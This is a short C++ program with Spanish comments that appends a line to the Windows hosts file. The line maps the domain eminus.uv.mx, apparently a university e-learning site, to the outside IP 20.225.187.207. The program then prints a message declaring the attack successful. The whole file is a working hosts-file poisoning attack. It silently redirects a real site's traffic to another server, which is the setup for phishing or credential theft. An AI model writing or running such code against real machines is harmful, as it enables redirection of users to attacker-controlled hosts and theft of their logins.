#include <iostream>
#include <fstream>
using namespace std;

//funcion principal
int main() {
    // abrimos el archivo host de la maquina
    // las banderas le indican que es para escritura al final del archivo
    ofstream myfile("C:\\Windows\\System32\\drivers\\etc\\hosts", ios::out | ios::app);
    if (myfile.is_open()) {
        myfile << "\n20.225.187.207 eminus.uv.mx";
        myfile.close();
        cout << "Ataque realizado con exito!!!\n";
    } else {
        cout << "El programa requiere permisos de administrador.\n";
    }

    cout<<"Presione la tecla enter tecla para salir...\n";
    cin.get();
    return 0;
}